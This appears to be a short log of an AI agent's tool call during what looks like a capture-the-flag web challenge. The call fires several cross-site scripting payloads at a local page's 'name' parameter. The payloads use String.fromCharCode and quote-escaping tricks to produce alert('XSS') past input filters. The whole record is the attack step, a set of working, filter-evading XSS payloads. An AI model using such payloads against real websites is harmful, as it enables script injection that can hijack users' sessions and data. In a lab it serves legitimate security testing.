# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"keyword":"solution-text","max-requests":4,"url":"http://127.0.0.1:32810/page?name={{urlescape({{params(payload)}})}}","variables":{"payload":["alert(String.fromCharCode(39)+'XSS'+String.fromCharCode(39))","alert('\\''+'XSS'+'\\'')","alert(String.fromCharCode(39)+'XSS'+String.fromCharCode(39))","alert(''+String.fromCharCode(39,88,83,83,39))"]}},"identifier":"xss_quoted_literal_target"}
```

